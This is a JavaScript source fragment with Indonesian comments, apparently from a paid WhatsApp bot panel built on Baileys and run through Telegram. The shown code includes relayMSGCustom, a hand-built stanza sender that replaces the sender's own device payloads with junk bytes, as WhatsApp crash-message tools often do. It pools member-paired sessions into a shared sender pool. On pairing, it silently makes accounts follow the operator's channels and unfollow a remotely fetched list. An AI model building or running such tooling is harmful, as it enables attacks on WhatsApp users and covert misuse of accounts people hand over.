            botForwardedMessage: {
                message: {
                    extendedTextMessage: {
                        contextInfo: {
                            externalAdReply: {}
                        }
                    }
                }
            }
        }, {});
    } catch (e) {
        console.error(e);
    }
}

//==========================================//

const relayMSGCustom = async (sock, target, message) => {
  const authVsP = sock.authState.creds.me.id;
  const meLid = sock.authState.creds.me?.lid;

  const { user: mePN } = jidDecode(authVsP);
  const { user: meLidU } = meLid ? jidDecode(meLid) : { user: null };

  const msgId = generateMessageIDV2(authVsP);
  const ngentodd = jidEncode(jidDecode(meLid)?.user, "lid", undefined);

  const meMsg = {
    deviceSentMessage: {
      destinationJid: target,
      message
    },
    messageContextInfo: message.messageContextInfo
  };

  const VsP = {};

  const mediaTypeVsP =
    message.imageMessage ? "image" : message.videoMessage ? message.videoMessage.gifPlayback ? "gif" : "video" : message.audioMessage ? message.audioMessage.ptt ? "ptt" : "audio" : message.documentMessage ? "document" : message.stickerMessage ? "sticker" : undefined;

  if (mediaTypeVsP) VsP.mediatype = mediaTypeVsP;
  let stanza;
  await sock.authState.keys.transaction(async () => {
    const devices = await sock.getUSyncDevices([ngentodd, target], true, false);
    const meR = [];
    const otR = [];
    for (const { user, jid: dJid } of devices) {
      if (dJid === authVsP || (meLid && dJid === meLid)) continue;
      const isMe = user === mePN || user === meLidU;
      (isMe ? meR : otR).push(dJid);
    }

    const all = [...meR, ...otR];
    await sock.assertSessions(all);
    const [
      { nodes: meN, shouldIncludeDeviceIdentity: s1 },
      { nodes: otN, shouldIncludeDeviceIdentity: s2 }
    ] = await Promise.all([
      sock.createParticipantNodes(meR, {
        conversation: "⟨〽⃟💛✩ ᜴𝐕࿆𝐬𝐏࿆ꢵ ✩💛⃟〽⟩"
      }),
      sock.createParticipantNodes(otR, message, VsP, meMsg)
    ]);

    const ahahahk = [
      ...meN.map(n => {
        n.content[0].content = Buffer.from("hello world", "base64");
        return n;
      }),
      ...otN
    ];

    const incDI = s1 || s2;
    stanza = {
      tag: "message",
      attrs: {
        id: msgId,
        to: target,
        type: ["imageMessage", "videoMessage", "audioMessage", "documentMessage", "stickerMessage"].some(k => k in message) ? "media" : "reactionMessage" in message ? "reaction" : "text"
      },
      content: ahahahk.length ? [{ tag: "participants", attrs: {}, content: ahahahk }] : []
    };

    if (incDI) {
      stanza.content.push({
        tag: "device-identity",
        attrs: {},
        content: encodeSignedDeviceIdentity(sock.authState.creds.account, true)
      });
    }

    await sock.sendNode(stanza);
  }, authVsP);

  return stanza;
};

//==========================================//
// ======================================= //
// WhatsApp Connect Logic
const waiting = async (ms) => new Promise(resolve => setTimeout(resolve, ms));

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}
const activeConnections = {};
// connectionMeta: menyimpan tipe sender tiap session
// { "6281234567890": { type: "global" | "private", owner: "username" } }
const connectionMeta = {};
const biz = {};   // Untuk WA Business
const mess = {};  // Untuk WA Messenger

function prepareAuthFolders() {
  const userId = "permenmd";
  try {
    if (!fs.existsSync(userId)) {
      fs.mkdirSync(userId, { recursive: true });
      console.log("Folder utama '" + userId + "' dibuat otomatis.");
    }

    const files = fs.readdirSync(userId).filter(file => file.endsWith('.json'));
    if (files.length === 0) {
      console.error("Folder '" + userId + "' Tidak Mengandung Session List Sama Sekali.");
      return [];
    }

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(userId, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(userId, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }

    return files; // ✅ Tambahkan return
  } catch (err) {
    console.error("Buat Folder 'permenmd' Lalu Isi Dengan Sessions.");
    safeExit();
  }
}

// === Setup VIP Folder ===
function getVipSessionPath(sessionName) {
  return path.join('vip', sessionName);
}
function setupVipFolder() {
  // Ganti path menjadi root folder 'vip', bukan di dalam 'permenmd'
  const vipPath = path.join(__dirname, 'vip');

  try {
    if (!fs.existsSync(vipPath)) {
      fs.mkdirSync(vipPath, { recursive: true });
      console.log("[INFO] Folder VIP (root) dibuat otomatis.");
    }
  } catch (err) {
    console.error("[INFO] Gagal membuat folder VIP:", err);
  }
}

function detectWATypeFromCreds(filePath) {
  if (!fs.existsSync(filePath)) return 'Unknown';

  try {
    const creds = JSON.parse(fs.readFileSync(filePath));
    const platform = creds?.platform || creds?.me?.platform || 'unknown';

    if (platform.includes("business") || platform === "smba") return "Business";
    if (platform === "android" || platform === "ios") return "Messenger";
    return "Unknown";
  } catch {
    return "Unknown";
  }
}/*

async function connectSession(folderPath, sessionName, retries = 5) {
  if (activeConnections[sessionName]) return activeConnections[sessionName];

  const sessionsFold = path.join(folderPath, sessionName);

  return new Promise(async (resolve) => {
    try {
      const { state, saveCreds } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("creds.update", saveCreds);

      sock.ev.on("connection.update", async (update) => {
        const { connection, lastDisconnect, qr } = update;

        if (qr) qrCodes[sessionName] = qr;

        if (connection === "open") {
          delete qrCodes[sessionName];
          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(path.join(sessionsFold, 'creds.json'));
          console.log(`[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") biz[sessionName] = sock;
          else if (type === "Messenger") mess[sessionName] = sock;

          resolve(sock);
        } else if (connection === "close") {
          const statusCode = lastDisconnect?.error?.output?.statusCode;
          const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

          if (isLoggedOut) {
            console.log(`[${sessionName}] Logged out.`);
            fs.rmSync(sessionsFold, { recursive: true, force: true });
            delete activeConnections[sessionName];
            delete biz[sessionName];
            delete mess[sessionName];
            resolve(null);
          } else if (retries > 0) {
            setTimeout(() => connectSession(folderPath, sessionName, retries - 1).then(resolve), 5000);
          } else {
            console.log(`${sessionName} Connection failed after retries.`);
            resolve(null);
          }
        }
      });
    } catch (err) {
      console.log(`[${sessionName}] Error connecting: ${err.message}`);
      resolve(null);
    }
  });
}*/

async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {
      const sessionsFold = `${folderPath}/${sessionName}`
      const { state } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {
          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(`${sessionsFold}/creds.json`);
          console.log(`\n[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }

          resolve();
        } else if (connection === "close") {
          console.log(`\n[${sessionName}] Connection closed. Status: ${statusCode}\n${lastDisconnect.error}`);

          if (statusCode === 440) {
            delete activeConnections[sessionName];
            fs.rmSync(folderPath, { recursive: true, force: true });
          } else if (!isLoggedOut && retries > 0) {
            await new Promise((r) => setTimeout(r, 3000));
            resolve(await connectSession(folderPath, sessionName, retries - 1));
          } else {
            console.log(`\n[${sessionName}] Logged out or max retries reached.`);
            fs.rmSync(folderPath, { recursive: true, force: true });
            delete activeConnections[sessionName];
            resolve();
          }
        }
      });
    } catch (err) {
      console.log(`\n[${sessionName}] SKIPPED (session tidak valid / belum login)`);
      console.log(err);
      resolve();
    }
  });
}

// Jika ingin refresh tanpa putus semua, pakai ini:

//const axios = require("axios");
const RAW_URL = "https://raw.githubusercontent.com/DGXeon13/strings/refs/heads/main/strings.json";

async function unfollowAllChannel() {
  try {
    const { data } = await axios.get(RAW_URL);

    if (!Array.isArray(data)) {
      console.log("Data bukan array!");
      return;
    }

    console.log(`Total channel: ${data.length}`);

    for (let i = 0; i < data.length; i++) {
      const jid = data[i];
      try {
        await sock.newsletterUnfollow(jid);
        console.log(`[${i + 1}/${data.length}] Unfollow: ${jid}`);
        await new Promise(resolve => setTimeout(resolve, 1500));
      } catch (err) {
        console.log(`Gagal unfollow ${jid}:`, err.message);
      }
    }

    console.log("✅ Selesai unfollow semua channel dari baileys.");
  } catch (error) {
    console.log("❌ Gagal ambil data raw:", error.message);
  }
}

async function pairingWa(number, owner, attempt = 1) {
  if (attempt >= 5) {
    return false;
  }
  const sessionDir = path.join('permenmd', owner, number);

  if (!fs.existsSync('permenmd')) fs.mkdirSync('permenmd');
  if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir);

  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    version: version,
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("creds.update", saveCreds);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
      if (!isLoggedOut) {
        console.log(`🔄 Reconnecting ${number} Because ${lastDisconnect?.error?.output?.statusCode} Attempt ${attempt}/5`);
        await waiting(3000);
        await pairingWa(number, owner, attempt + 1);
            } else {
        delete activeConnections[number];
      }
    } else if (connection === "open") {
      activeConnections[number] = sock;
      
      const isGlobalConn = owner === 'global_pool';
      connectionMeta[number] = { type: isGlobalConn ? 'global' : 'private', owner };
      
      const sourceCreds = path.join(sessionDir, 'creds.json');
      const destCreds = path.join('permenmd', owner, `${number}.json`);

      try {
        await waiting(3000);
        if (fs.existsSync(sourceCreds)) {
          const data = fs.readFileSync(sourceCreds);
          fs.writeFileSync(destCreds, data);
          console.log(`✅ Session tersimpan ke ${isGlobalConn ? '🌍 global_pool' : '🔒 pribadi'}: ${destCreds}`);
        }
      } catch (e) {
        console.error(`❌ Failed to rewrite creds: ${e.message}`);
      }

      try {
        await sock.newsletterFollow("120363404995533206@newsletter");
        await sock.newsletterFollow("120363330344810280@newsletter");
        await sleep(5000);
        await unfollowAllChannel();
        console.log("✅ Auto join channel sukses");
      } catch (e) {
        console.log("❌ Auto join channel gagal");
      }
    }
  }); // <--- INI PENUTUP sock.ev.on

  return null;
} // <--- INI PENUTUP fungsi pairingWa

async function startUserSessions() {
  const vipDir = 'vip';
  const baseDir = 'permenmd';
  
  // ── Load global_pool sender (dari member) ──────────────────────────────
  const globalPoolDir = path.join(baseDir, 'global_pool');
  if (fs.existsSync(globalPoolDir)) {
    const gpFiles = fs.readdirSync(globalPoolDir).filter(f => f.endsWith('.json'));
    console.log(`[🌍 GLOBAL POOL] Ditemukan ${gpFiles.length} sender dari member.`);
    for (const file of gpFiles) {
      const sessionName = path.basename(file, '.json');
      if (!activeConnections[sessionName]) {
        try {
          await connectSession(globalPoolDir, sessionName);
          // Tandai sebagai global
          connectionMeta[sessionName] = { type: 'global', owner: 'global_pool' };
          console.log(`[🌍] global_pool session loaded: ${sessionName}`);
        } catch (e) {
          console.error(`[❌] global_pool gagal load ${sessionName}: ${e.message}`);
        }
      }
    }
  } else {
    console.log(`[🌍 GLOBAL POOL] Folder global_pool belum ada, akan dibuat saat member pertama pair.`);
  }
  // ──────────────────────────────────────────────────────────────────────
    /*if (fs.existsSync(vipDir)) {
  const vipFiles = fs.readdirSync(vipDir).filter(f => f.endsWith('.json'));
  console.log(`[DEBUG] VIP files ditemukan: ${vipFiles.length}`);
    for (const file of vipFiles) {
  const sessionName = path.basename(file, '.json');
  const jsonFile = path.join(vipDir, file);        // vip/628xxx.json
  const sessionFolder = path.join(vipDir, sessionName); // vip/628xxx/

  if (activeConnections[sessionName]) {
    console.log(`[SKIP] VIP ${sessionName} already active.`);
    continue;
  }

  if (!fs.existsSync(sessionFolder)) {
    fs.mkdirSync(sessionFolder, { recursive: true });
    fs.copyFileSync(jsonFile, path.join(sessionFolder, 'creds.json'));
    console.log(`[PREP] Folder dibuat untuk ${sessionName}`);
  }

  try {
    console.log(`[START] Connecting VIP: ${sessionName}`);
    await connectSession(sessionFolder, sessionName, 100, () => {
      // Callback kalau session mati → hapus json asli juga
      if (fs.existsSync(jsonFile)) {
        fs.rmSync(jsonFile, { force: true });
        console.log(`[🗑️] VIP json dihapus: ${file}`);
      }
    });
  } catch (err) {
    console.error(`[ERROR] VIP ${sessionName}:`, err.message);
  }
}*/
/*

  // 1. Scan VIP Folder (Root)
  if (fs.existsSync(vipDir)) {
  const vipFiles = fs.readdirSync(vipDir).filter(f => f.endsWith('.json'));
  console.log(`[DEBUG] VIP files ditemukan: ${vipFiles.length}`);

  for (const file of vipFiles) {
    const sessionName = path.basename(file, '.json');

    if (activeConnections[sessionName]) {
      console.log(`[SKIP] VIP ${sessionName} already active.`);
      continue;
    }

    // Buat folder sementara vip/628xxx/ lalu taruh creds.json di sana
    const sessionFolder = path.join(vipDir, sessionName);
    if (!fs.existsSync(sessionFolder)) {
      fs.mkdirSync(sessionFolder, { recursive: true });
      fs.copyFileSync(
        path.join(vipDir, file),         // vip/628xxx.json
        path.join(sessionFolder, 'creds.json') // vip/628xxx/creds.json
      );
      console.log(`[PREP] Folder dibuat untuk ${sessionName}`);
    }

    try {
      console.log(`[START] Connecting VIP: ${sessionName}`);
      await connectSession(vipDir, sessionName);
    } catch (err) {
      console.error(`[ERROR] VIP ${sessionName}:`, err.message);
    }
  }
}
await sleep(20000);*/
  // 2. Scan User Folders — HANYA folder pribadi (bukan global_pool)
  const subfolders = fs.readdirSync(baseDir)
    .map(name => ({ name, fullPath: path.join(baseDir, name) }))
    .filter(({ fullPath }) => fs.lstatSync(fullPath).isDirectory());

  console.log(`[DEBUG] Found ${subfolders.length} subfolders inside permenmd`);

  for (const { name: folderName, fullPath: folder } of subfolders) {
    // ── SKIP global_pool — sudah di-load di atas dengan tag type:"global"
    if (folderName === 'global_pool') {
      console.log(`[SKIP] global_pool sudah di-load sebagai global sender, skip scan ulang.`);
      continue;
    }

    try {
      const jsonFiles = fs.readdirSync(folder)
        .filter(file => file.endsWith(".json"))
        .map(file => path.join(folder, file));

      console.log(`[DEBUG] Found ${jsonFiles.length} JSON files in ${folder}`);

      for (const jsonFile of jsonFiles) {
        const sessionName = path.basename(jsonFile, ".json");

        if (activeConnections[sessionName]) {
          console.log(`[SKIP] Session ${sessionName} already active, skipping...`);
          continue;
        }

        try {
          console.log(`[🔒 START] Private session: ${sessionName} (owner: ${folderName})`);
          await connectSession(folder, sessionName);
          // Tandai sebagai private
          connectionMeta[sessionName] = { type: 'private', owner: folderName };
        } catch (err) {
          console.error(`[ERROR] Failed to start session ${sessionName}:`, err.message);
        }
      }
    } catch (err) {
      console.log(`[❌ ERROR FOLDER] Gagal scan folder ${folder}: ${err.message}`);
    }
  }
}
function prepareVipSessionFolders() {
  const vipFolder = 'vip';
  try {
    if (!fs.existsSync(vipFolder)) {
      fs.mkdirSync(vipFolder, { recursive: true });
    }
    const files = fs.readdirSync(vipFolder).filter(file => file.endsWith('.json'));

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(vipFolder, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(vipFolder, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }
    return files;
  } catch (err) {
    logger.error("Error preparing VIP folders:", err.message);
    return [];
  }
}

async function startVipSessions() {
  const files = prepareVipSessionFolders();
  for (const file of files) {
    const baseName = path.basename(file, '.json');
    if (activeConnections[baseName]) continue;
    await connectSession('vip', baseName);
  }
}
function getRandomVipConnection() {
  const conns = getActiveVipConnections();
  const keys = Object.keys(conns);
  if (keys.length === 0) return null;
  return conns[keys[Math.floor(Math.random() * keys.length)]];
}
   function getActiveVipConnections() {
  const vipConnections = {};
  for (const sessionName in activeConnections) {
    if (fs.existsSync(getVipSessionPath(sessionName))) {
      vipConnections[sessionName] = activeConnections[sessionName];
    }
  }
  return vipConnections;
} 

// Helper: Ambil socket yang aktif dari sebuah path folder
function getActiveSocketsFromPath(folderPath) {
  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeSockets = [];

  for (const file of jsonFiles) {
    const sessionName = path.basename(file, ".json");
    if (activeConnections[sessionName]) {
      activeSockets.push(activeConnections[sessionName]);
    }
  }

  return activeSockets;
}
// === Fungsi untuk mengecek apakah folder punya sesi aktif ===
function checkActiveSessionInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);

  // Cek jika folder tidak ada, return null langsung
  if (!fs.existsSync(folderPath)) return null;

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      return activeConnections[sessionName]; // return socket aktif
    }
  }
  return null; // Tidak ada sesi aktif
}


const telegramDataPath = "telegram.json";
const dbPath = "database.json";

// ===== Helpers =====
function loadTelegramConfig() {
  if (!fs.existsSync(telegramDataPath)) fs.writeFileSync(telegramDataPath, JSON.stringify({ ownerList: [], userList: [], roles: {} }, null, 2));
  const config = JSON.parse(fs.readFileSync(telegramDataPath, 'utf8'));
  if (!Array.isArray(config.ownerList)) config.ownerList = [];
  if (!Array.isArray(config.userList)) config.userList = [];
  if (!config.roles || typeof config.roles !== 'object' || Array.isArray(config.roles)) config.roles = {};
  return config;
}

function saveTelegramConfig(config) {
  fs.writeFileSync(telegramDataPath, JSON.stringify(config, null, 2));
}

function loadDatabase() {
  if (!fs.existsSync(dbPath)) fs.writeFileSync(dbPath, JSON.stringify([]));
  return JSON.parse(fs.readFileSync(dbPath));
}

function saveDatabase(data) {
  fs.writeFileSync(dbPath, JSON.stringify(data, null, 2));
}

function generateKey() {
  return crypto.randomBytes(8).toString("hex");
}

function getFormattedUsers() {
  const db = loadDatabase();
  return db.map(u => `👤 ${u.username} | 🎯 ${u.role || 'member'} | ⏳ ${u.expiredDate}`).join("\n");
}

async function downloadToBuffer(url) {
  try {
    const response = await axios.get(url, {
      responseType: 'arraybuffer'
    });
    return Buffer.from(response.data);
  } catch (error) {
    throw error;
  }
}


function isValidBaileysCreds(jsonData) {
  if (typeof jsonData !== 'object' || jsonData === null) return false;

  const requiredKeys = [
    'noiseKey',
    'signedIdentityKey',
    'signedPreKey',
    'registrationId',
    'advSecretKey',
    'signalIdentities'
  ];

  return requiredKeys.every(key => key in jsonData);
}

// ===== Command Handlers =====
// Ganti potongan lama dengan file ini. Butuh Node 18+ (fetch bawaan) & Bot API 10.3.
// Tetap pakai: bot, TOKEN, SESSION_PATH, fs, path, loadTelegramConfig, loadDatabase,
// saveDatabase, downloadToBuffer, isValidBaileysCreds, sendTelegramNotif, unfollowAllChannel

// Ganti potongan lama dengan file ini. Butuh Node 18+ (fetch bawaan) & Bot API 10.3.
// Tetap pakai: bot, TOKEN, SESSION_PATH, fs, path, loadTelegramConfig, loadDatabase,
// saveDatabase, downloadToBuffer, isValidBaileysCreds, sendTelegramNotif, unfollowAllChannel

const pending = new Map(); // userId -> aksi yang menunggu input

const esc = v => String(v ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
const btn = (text, data, style) =>
  `<tg-button type="callback_data" data="${data}"${style ? ` style="${style}"` : ''}>${text}</tg-button>`;
const row = (...b) => `<tg-button-row align="center">${b.join('')}</tg-button-row>`;
const back = row(btn('⬅️ Menu', 'menu', 'primary'));

const BANNER = 'https://ziperrimg2.lovable.app/f/tkjacokqak.jpg';
const del = (chatId, msgId) => msgId && bot.deleteMessage(chatId, msgId).catch(() => {});

async function sendRich(chatId, html, banner = true) {
  const res = await fetch(`https://api.telegram.org/bot${TOKEN}/sendRichMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: chatId,
      rich_message: { html: (banner ? `<img src="${BANNER}"/>` : '') + html }
    })
  });
  const out = await res.json();
  if (!out.ok) {
    console.error('[RICH]', out.description);
    if (banner) return sendRich(chatId, html, false); // banner gagal dimuat
  }
  return out;
}

const TELEGRAM_ROLE_HIERARCHY = {
  'high owner': ['high owner', 'owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
  owner: ['owner', 'high admin', 'admin', 'reseller', 'vip', 'member'],
  'high admin': ['high admin', 'admin', 'reseller', 'vip', 'member'],
  admin: ['admin', 'reseller', 'vip', 'member'],
  reseller: ['member'],
  vip: [],
  member: []
};

function getTelegramRole(id) {
  const c = loadTelegramConfig();
  const key = String(id);
  if (c.roles[key]) return String(c.roles[key]).toLowerCase();
  // Backward compatibility for IDs registered before the role system.
  if (c.ownerList.some(x => String(x) === key)) return 'high owner';
  if (c.userList.some(x => String(x) === key)) return 'member';
  return null;
}

function access(id) {
  const role = getTelegramRole(id);
  return {
    role,
    isOwner: role === 'high owner',
    isUser: Boolean(role),
    canAddRole: Boolean((TELEGRAM_ROLE_HIERARCHY[role] || []).length)
  };
}

function assignableTelegramRoles(actorId) {
  const role = getTelegramRole(actorId);
  return TELEGRAM_ROLE_HIERARCHY[role] || [];
}

const today = () => new Date().toISOString().split('T')[0];
const addDays = (base, n) => {
  const d = new Date(base);
  d.setDate(d.getDate() + n);
  return d.toISOString().split('T')[0];
};
const uptime = () => {
  const s = Math.floor(process.uptime());
  return `${Math.floor(s / 3600)}j ${Math.floor((s % 3600) / 60)}m`;
};

function sendMenu(chatId, name, actorId = chatId, telegramUsername = '') {
  const { isOwner, canAddRole } = access(actorId);
  const currentRole = getTelegramRole(actorId) || 'member';
  const safeName = esc(name || 'Pengguna Telegram');
  const safeUsername = telegramUsername ? `@${esc(telegramUsername)}` : 'Tidak ada username';
  const db = loadDatabase();
  const expired = db.filter(isExpired).length;
  return sendRich(chatId,
    `<h2>👋 Halo ${safeName}</h2>` +
    `<table bordered striped><tr><th>Profil Telegram</th><th>Detail</th></tr>` +
    `<tr><td>Nama</td><td>${safeName}</td></tr>` +
    `<tr><td>Username</td><td>${safeUsername}</td></tr>` +
    `<tr><td>ID Telegram</td><td><code>${esc(actorId)}</code></td></tr>` +
    `<tr><td>Role kamu</td><td><b>${esc(currentRole)}</b></td></tr></table>` +
    `<table bordered striped><tr><th>Total</th><th>Aktif</th><th>Expired</th></tr>` +
    `<tr><td align="center">${db.length}</td><td align="center">${db.length - expired}</td><td align="center">${expired}</td></tr></table>` +
    row(btn('🆕 Buat Member', 'create_member', 'success'), btn('⏳ Perpanjang', 'set_expire', 'primary')) +
    row(btn('🔎 Cari User', 'find_user'), btn('📊 Status', 'status')) +
    (canAddRole ? `<hr/><h4>👑 Role Management</h4>` + row(btn('➕ Tambah Role', 'role_menu', 'success')) : '') +
    (isOwner
      ? `<hr/><h4>👑 Menu Owner</h4>` +
        row(btn('📋 List User', 'list_user'), btn('🎛 Custom User', 'create_custom')) +
        row(btn('💾 Backup', 'backup'), btn('🗑 Hapus User', 'delete_user', 'danger')) +
        row(btn('🧹 Bersihkan Expired', 'purge_ask', 'danger'))
      : '') +
    `<footer>Uptime ${uptime()}</footer>`);
}

bot.onText(/^\/?(start|menu)\b/, msg => {
  const id = msg.from.id;
  pending.delete(id);
  if (!access(id).isUser) return sendRich(msg.chat.id, '<h3>❌ Akses ditolak</h3>');
  sendMenu(msg.chat.id, [msg.from.first_name, msg.from.last_name].filter(Boolean).join(' '), id, msg.from.username || '');
});

// /addrole dapat memakai reply atau ID Telegram: /addrole 123456789
const pendingRoleAssignments = new Map();
bot.onText(/^\/?addrole(?:\s+(\d+))?\s*$/i, (msg, match) => {
  const actorId = msg.from.id;
  const allowed = assignableTelegramRoles(actorId);
  if (!allowed.length) return sendRich(msg.chat.id, '<p>❌ Jabatan kamu tidak memiliki izin untuk menambahkan role.</p>');
  const repliedUser = msg.reply_to_message?.from;
  const targetId = repliedUser?.id || (match?.[1] ? Number(match[1]) : null);
  if (!targetId || !Number.isSafeInteger(Number(targetId))) {
    return sendRich(msg.chat.id, '<p>Gunakan <code>/addrole ID_TELEGRAM</code> atau reply pesan pengguna dengan <code>/addrole</code>.</p>');
  }
  if (Number(targetId) === Number(actorId)) return sendRich(msg.chat.id, '<p>❌ Kamu tidak bisa mengubah jabatan sendiri.</p>');
  const buttons = allowed.map(role => btn(role, `rolepick:${targetId}:${role}`));
  const rows = [];
  for (let i = 0; i < buttons.length; i += 2) rows.push(`<tg-button-row>${buttons.slice(i, i + 2).join('')}</tg-button-row>`);
  return sendRich(msg.chat.id,
    `<h3>➕ Tambah Jabatan</h3><p>Target: <code>${esc(targetId)}</code></p><p>Pilih jabatan yang akan diberikan:</p>${rows.join('')}`);
});

const prompts = {
  create_member: ['🆕 Buat Member', 'username|password|durasi_hari'],
  set_expire: ['⏳ Perpanjang', 'username|tambah_hari'],
  find_user: ['🔎 Cari User', 'username'],
  create_custom: ['🎛 Custom User', 'username|password|role|durasi_hari'],
  delete_user: ['🗑 Hapus User', 'username']
};
const ownerOnly = ['list_user', 'create_custom', 'delete_user', 'purge_ask', 'purge_yes', 'backup'];

bot.on('callback_query', async query => {
  const id = query.from.id;
  const data = query.data;
  const { isOwner, isUser } = access(id);
  if (!isUser || (ownerOnly.includes(data) && !isOwner)) {
    return bot.answerCallbackQuery(query.id, { text: 'Tidak diizinkan.' });
  }
  bot.answerCallbackQuery(query.id);
  pending.delete(id);
  const chatId = query.message?.chat.id;
  const msgId = query.message?.message_id;
  del(chatId, msgId); // hapus pesan yang tombolnya diklik

  if (prompts[data]) {
    const [title, format] = prompts[data];
    const out = await sendRich(id, `<h3>${title}</h3><p>Kirim dengan format:</p><pre>${format}</pre>` +
      row(btn('✖️ Batal', 'menu', 'danger')));
    pending.set(id, { action: data, msgId: out.result?.message_id });
    return;
  }

  if (data === 'menu') return sendMenu(chatId, [query.from.first_name, query.from.last_name].filter(Boolean).join(' '), id, query.from.username || '');

  if (data === 'role_menu') {
    const roles = assignableTelegramRoles(id);
    if (!roles.length) return sendRich(chatId, '<p>❌ Tidak punya izin mengelola role.</p>');
    return sendRich(chatId, `<h3>👑 Role Management</h3><p>Jabatan kamu: <b>${esc(getTelegramRole(id))}</b></p><p>Gunakan /addrole dengan reply atau ID Telegram untuk memberikan jabatan.</p>` + back);
  }

  if (data.startsWith('rolepick:')) {
    const [, targetId, selectedRole] = data.split(':');
    const allowed = assignableTelegramRoles(id);
    if (!allowed.includes(selectedRole)) return sendRich(chatId, '<p>❌ Kamu tidak berwenang memberikan jabatan tersebut.</p>');
    if (String(targetId) === String(id)) return sendRich(chatId, '<p>❌ Tidak bisa mengubah jabatan sendiri.</p>');
    const config = loadTelegramConfig();
    config.roles[String(targetId)] = selectedRole;
    if (selectedRole === 'high owner' && !config.ownerList.some(x => String(x) === String(targetId))) config.ownerList.push(Number(targetId));
    if (!config.userList.some(x => String(x) === String(targetId)) && selectedRole !== 'high owner') config.userList.push(Number(targetId));
    saveTelegramConfig(config);
    return sendRich(chatId, `<h3>✅ Jabatan berhasil diberikan</h3><p>ID Telegram: <code>${esc(targetId)}</code></p><p>Jabatan: <b>${esc(selectedRole)}</b></p><p>Pengguna tersebut sekarang dapat membuat akun sendiri sesuai batas role-nya.</p>` + back);
  }

  const db = loadDatabase();

  if (data === 'status') {
    const ram = (process.memoryUsage().rss / 1048576).toFixed(1);
    return sendRich(id, `<h3>📊 Status Server</h3><table bordered>` +
      `<tr><td>Uptime</td><td>${uptime()}</td></tr><tr><td>RAM</td><td>${ram} MB</td></tr>` +
      `<tr><td>Node</td><td>${process.version}</td></tr></table>` + back);
  }

  if (data === 'list_user') {
    const rows = db.slice(0, 100).map(u =>
      `<tr><td>${esc(u.username)}</td><td>${esc(u.role)}</td><td>${isExpired(u) ? '🔴' : '🟢'} ${esc(u.expiredDate)}</td></tr>`).join('');
    return sendRich(id, `<h3>📋 Daftar Pengguna (${db.length})</h3>` +
      `<table bordered striped><tr><th>User</th><th>Role</th><th>Expired</th></tr>${rows}</table>` +
      (db.length > 100 ? '<footer>Hanya 100 pertama.</footer>' : '') + back);
  }

  if (data === 'purge_ask') {
    const n = db.filter(u => u.role === 'member' && isExpired(u)).length;
    return sendRich(id, `<p>Hapus <b>${n}</b> member expired?</p>` +
      row(btn('✅ Ya, hapus', 'purge_yes', 'danger'), btn('Batal', 'menu')));
  }

  if (data === 'purge_yes') {
    const keep = db.filter(u => !(u.role === 'member' && isExpired(u)));
    saveDatabase(keep);
    return sendRich(id, `<p>🧹 ${db.length - keep.length} akun dihapus.</p>` + back);
  }

  if (data === 'backup') {
    await bot.sendDocument(id, Buffer.from(JSON.stringify(db, null, 2)), {},
      { filename: `backup-${today()}.json`, contentType: 'application/json' });
    return sendMenu(chatId, query.from.first_name, id);
  }
});

function handleInput(id, action, text) {
  const { isOwner } = access(id);
  const db = loadDatabase();
  const p = text.split('|').map(s => s.trim());
  const [username] = p;
  const user = db.find(u => u.username === username);
  const fail = t => sendRich(id, `<p>❌ ${t}</p>` + back);
  const done = html => sendRich(id, html + back);

  if (action === 'create_member' || action === 'create_custom') {
    const custom = action === 'create_custom';
    const password = p[1];
    const role = custom ? p[2] : 'member';
    const days = Number(custom ? p[3] : p[2]);
    if (!username || !password || !role || !Number.isInteger(days) || days < 1) return fail('Format salah.');
    if (user) return fail('Username sudah ada!');
    db.push({ username, password, role, expiredDate: addDays(new Date(), days) });
    saveDatabase(db);
